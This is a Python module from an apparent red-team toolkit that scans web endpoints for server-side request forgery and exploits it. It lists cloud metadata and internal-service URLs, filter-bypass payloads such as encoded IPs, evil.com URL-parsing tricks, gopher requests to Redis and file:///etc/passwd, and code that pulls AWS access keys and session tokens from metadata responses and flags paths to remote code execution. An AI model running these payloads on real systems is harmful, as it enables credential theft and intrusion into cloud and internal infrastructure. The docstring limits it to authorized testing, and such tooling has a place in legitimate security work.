"""ARES Red Team - Server-Side Request Forgery (SSRF) Exploitation
Discovers and exploits SSRF to access internal services, cloud metadata,
and chain to RCE via internal admin panels.
For authorized penetration testing exercises only.
"""

from __future__ import annotations
import asyncio
import re
import urllib.parse
from dataclasses import dataclass, field
from typing import Optional

from tools.red.web_exploit import _http_request


@dataclass
class SSRFResult:
    vulnerable: bool = False
    param: str = ""
    endpoint: str = ""
    ssrf_type: str = ""  # basic, blind, partial
    internal_access: list[dict] = field(default_factory=list)
    cloud_metadata: dict = field(default_factory=dict)
    evidence: str = ""
    rce_chain: str = ""

    def to_dict(self):
        return {k: v for k, v in self.__dict__.items() if v}


# Internal targets to probe via SSRF
SSRF_INTERNAL_TARGETS = [
    # Cloud metadata endpoints
    ("http://169.254.169.254/latest/meta-data/", "AWS Metadata", "ami-id"),
    ("http://169.254.169.254/latest/meta-data/iam/security-credentials/", "AWS IAM Creds", "AccessKeyId"),
    ("http://169.254.169.254/latest/user-data", "AWS User Data", ""),
    ("http://metadata.google.internal/computeMetadata/v1/", "GCP Metadata", ""),
    ("http://169.254.169.254/metadata/instance?api-version=2021-02-01", "Azure Metadata", ""),
    ("http://100.100.100.200/latest/meta-data/", "Alibaba Metadata", ""),
    # Internal services
    ("http://127.0.0.1:80/", "Localhost HTTP", "<html"),
    ("http://127.0.0.1:8080/", "Localhost 8080", "<"),
    ("http://127.0.0.1:3000/", "Localhost 3000", "<"),
    ("http://127.0.0.1:6379/", "Redis", "redis"),
    ("http://127.0.0.1:9200/", "Elasticsearch", "cluster"),
    ("http://127.0.0.1:27017/", "MongoDB", ""),
    ("http://127.0.0.1:5432/", "PostgreSQL", ""),
    ("http://127.0.0.1:3306/", "MySQL", ""),
    ("http://localhost:8500/v1/agent/self", "Consul", "Config"),
    ("http://localhost:2375/version", "Docker API", "ApiVersion"),
    ("http://localhost:10250/pods", "Kubelet", "PodList"),
    # Internal network
    ("http://10.0.0.1/", "Internal 10.0.0.1", "<"),
    ("http://172.17.0.1/", "Docker Gateway", "<"),
    ("http://192.168.1.1/", "Internal Gateway", "<"),
]

# SSRF bypass techniques for filters
SSRF_BYPASSES = [
    # IP encoding bypasses
    ("http://0x7f000001/", "Hex IP"),
    ("http://2130706433/", "Decimal IP"),
    ("http://0177.0.0.1/", "Octal IP"),
    ("http://127.1/", "Short IP"),
    ("http://127.0.0.1.nip.io/", "DNS rebinding"),
    ("http://[::1]/", "IPv6 localhost"),
    ("http://[0:0:0:0:0:ffff:127.0.0.1]/", "IPv6-mapped IPv4"),
    # URL parsing bypasses
    ("http://evil.com@127.0.0.1/", "URL auth bypass"),
    ("http://127.0.0.1#@evil.com/", "Fragment bypass"),
    ("http://127.0.0.1%00@evil.com/", "Null byte"),
    ("http://127.0.0.1:80\\@evil.com/", "Backslash bypass"),
    # Protocol smuggling
    ("gopher://127.0.0.1:6379/_INFO%0d%0a", "Gopher Redis"),
    ("dict://127.0.0.1:6379/INFO", "Dict Redis"),
    ("file:///etc/passwd", "File protocol"),
]

# Parameters commonly vulnerable to SSRF
SSRF_PARAMS = [
    "url", "uri", "path", "dest", "redirect", "target", "rurl",
    "domain", "feed", "host", "site", "to", "out", "view",
    "page", "callback", "return", "next", "data", "reference",
    "proxy", "img", "image", "link", "src", "href", "file",
    "document", "folder", "root", "dir", "fetch", "load",
    "request", "api_url", "endpoint", "webhook",
]


async def detect_ssrf(target: str, port: int, path: str, param: str,
                       use_tls: bool = False) -> Optional[SSRFResult]:
    """Test a parameter for SSRF vulnerability."""
    result = SSRFResult(param=param, endpoint=path)

    # Test with internal targets
    for ssrf_url, desc, indicator in SSRF_INTERNAL_TARGETS:
        encoded = urllib.parse.quote(ssrf_url)

        # GET
        test_path = f"{path}?{param}={encoded}"
        status, body, _ = await _http_request(target, port, test_path, use_tls=use_tls, timeout=5)

        if status == 200 and body:
            # Check if we got internal content
            if indicator and indicator.lower() in body.lower():
                result.vulnerable = True
                result.ssrf_type = "basic"
                result.evidence = f"SSRF via {param} -> {desc}"
                result.internal_access.append({
                    "url": ssrf_url, "desc": desc,
                    "response": body[:300],
                })

                # Extract cloud metadata
                if "169.254.169.254" in ssrf_url:
                    result.cloud_metadata = _parse_cloud_metadata(body, ssrf_url)

                # Check for RCE chain potential
                if "Docker" in desc or "Kubelet" in desc or "Consul" in desc:
                    result.rce_chain = f"SSRF -> {desc} -> RCE possible"

                return result

            # Even without indicator, response different from normal = potential blind SSRF
            if len(body) > 10 and "<html" not in body.lower()[:50]:
                result.internal_access.append({
                    "url": ssrf_url, "desc": f"{desc} (possible)",
                    "response_size": len(body),
                })

    # Test bypass techniques if basic test failed
    for bypass_url, bypass_desc in SSRF_BYPASSES[:8]:
        encoded = urllib.parse.quote(bypass_url)
        test_path = f"{path}?{param}={encoded}"
        status, body, _ = await _http_request(target, port, test_path, use_tls=use_tls, timeout=3)

        if status == 200 and body and ("root:" in body or "ApiVersion" in body or "ami-id" in body):
            result.vulnerable = True
            result.ssrf_type = "bypass"
            result.evidence = f"SSRF via {bypass_desc}: {bypass_url}"
            result.internal_access.append({
                "url": bypass_url, "desc": bypass_desc,
                "response": body[:200],
            })
            return result

    if result.internal_access:
        result.vulnerable = True
        result.ssrf_type = "partial"
        return result

    return None


def _parse_cloud_metadata(body: str, url: str) -> dict:
    """Extract useful info from cloud metadata."""
    meta = {"provider": "unknown", "raw": body[:500]}
    if "169.254.169.254" in url:
        meta["provider"] = "AWS"
        if "AccessKeyId" in body:
            key_match = re.search(r'"AccessKeyId"\s*:\s*"([^"]+)"', body)
            secret_match = re.search(r'"SecretAccessKey"\s*:\s*"([^"]+)"', body)
            token_match = re.search(r'"Token"\s*:\s*"([^"]+)"', body)
            if key_match:
                meta["aws_access_key"] = key_match.group(1)
            if secret_match:
                meta["aws_secret_key"] = secret_match.group(1)[:10] + "..."
            if token_match:
                meta["aws_session_token"] = token_match.group(1)[:20] + "..."
    return meta


async def scan_for_ssrf(target: str, port: int = 80, use_tls: bool = False,
                         paths: list[str] = None) -> list[SSRFResult]:
    """Scan endpoints for SSRF."""
    if paths is None:
        paths = ["/", "/api", "/api/v1", "/fetch", "/proxy", "/load",
                 "/redirect", "/url", "/image", "/preview", "/webhook"]

    results = []
    sem = asyncio.Semaphore(5)  # Slow to avoid flooding

    async def _test(path, param):
        async with sem:
            r = await detect_ssrf(target, port, path, param, use_tls)
            if r and r.vulnerable:
                results.append(r)

    tasks = [_test(p, pr) for p in paths for pr in SSRF_PARAMS[:15]]
    await asyncio.gather(*tasks)
    return results
